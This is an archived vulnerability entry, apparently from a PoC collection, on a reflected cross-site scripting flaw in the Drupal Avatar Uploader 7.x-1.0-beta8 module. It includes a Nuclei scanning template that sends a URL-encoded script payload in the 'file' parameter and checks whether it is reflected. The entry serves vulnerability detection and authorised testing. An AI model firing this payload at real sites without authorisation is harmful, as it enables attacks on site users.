---
title: 'drupal-avatar-xss: Drupal Avatar Uploader - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: drupal
product: Drupal Avatar Uploader
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/drupal/drupal-avatar-xss.yaml
biupoc_url: https://poc.biu.life/ti/WzKalseLRPneq7Fcgr8gxvWwb_IX7WjKQ4uhjFEul18gJQFyEfD8_DW2ijUE66spnZnZij_GehT1s162woSksW7nM0JIqYfgg77b8Dza4ZD2
references:
- https://www.exploit-db.com/exploits/50841
- https://github.com/projectdiscovery/nuclei-templates/issues/4138
- https://www.vulncheck.com/advisories/drupal-avatar-uploader-7-x-beta8-reflected-xss
- https://github.com/advisories/GHSA-5wqc-2q4r-vhrf
- https://docs.escape.tech/documentation/reference/vulnerabilities/drupal_avatar_xss/
- https://www.drupal.org/project/avatar_uploader
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
---

# drupal-avatar-xss: Drupal Avatar Uploader - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WzKalseLRPneq7Fcgr8gxvWwb_IX7WjKQ4uhjFEul18gJQFyEfD8_DW2ijUE66spnZnZij_GehT1s162woSksW7nM0JIqYfgg77b8Dza4ZD2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Drupal Avatar Uploader
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Drupal Avatar Uploader v7.x-1.0-beta8 plugin contains a cross-site scripting vulnerability in the slider import search feature and tab parameter via plugin settings.

## PoC

```yaml
id: drupal-avatar-xss

info:
  name: Drupal Avatar Uploader - Cross-Site Scripting
  author: bywalks
  severity: high
  description: |
    Drupal Avatar Uploader v7.x-1.0-beta8 plugin contains a cross-site scripting vulnerability in the slider import search feature and tab parameter via plugin settings.
  reference:
    - https://www.exploit-db.com/exploits/50841
    - https://packetstormsecurity.com/files/166409/Drupal-Avatar-Upload-7.x-1.0-beta8-Cross-Site-Scripting.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,drupal,edb,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/avatar_uploader.pages.inc?file=%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<div><script>alert(document.domain)</script></div>"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ec7496ee28b48183dcb531a7354a15ad0cdcb91a60c6dd385ed9b7bb8dd6f14b022100d38f5736bc7f93a258f6eb2ff70ad6a04980255213708b36f83143e0383fe91c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_drupal-avatar-xss-drupal-avatar-uploader-cross-site-scripting.yaml`](../../pocs/2025/2025_drupal-avatar-xss-drupal-avatar-uploader-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/drupal/drupal-avatar-xss.yaml
- https://www.exploit-db.com/exploits/50841
- https://github.com/projectdiscovery/nuclei-templates/issues/4138
- https://www.vulncheck.com/advisories/drupal-avatar-uploader-7-x-beta8-reflected-xss
- https://github.com/advisories/GHSA-5wqc-2q4r-vhrf
- https://docs.escape.tech/documentation/reference/vulnerabilities/drupal_avatar_xss/
- https://www.drupal.org/project/avatar_uploader
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
